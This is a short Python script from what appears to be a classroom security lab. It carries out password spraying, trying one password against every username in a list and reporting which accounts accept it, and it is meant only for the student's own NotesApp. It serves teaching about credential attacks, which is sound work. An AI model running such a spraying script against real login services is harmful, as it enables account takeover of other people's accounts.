"""spray.py - try ONE password on every account of a list.

Class 13 lab. Use it ONLY on your own NotesApp, on your own machine.

    python3 spray.py teach123 users.txt
"""
import sys
import time

from guess import try_login

if __name__ == "__main__":
    password, userlist = sys.argv[1], sys.argv[2]
    usernames = open(userlist).read().split()
    answers = {}                      # status code -> how many times we got it
    found = []
    start = time.time()
    for n, username in enumerate(usernames, 1):
        status = try_login(username, password)
        answers[status] = answers.get(status, 0) + 1
        print(f"try {n:3}  {username:15} -> {status}")
        if status == 302:
            found.append(username)
    seconds = time.time() - start

    print()
    print(f"{n} accounts, one try each, in {seconds:.1f} seconds. Answers: {answers}")
    print(f"FOUND: {len(found)} accounts open with '{password}': {found}")
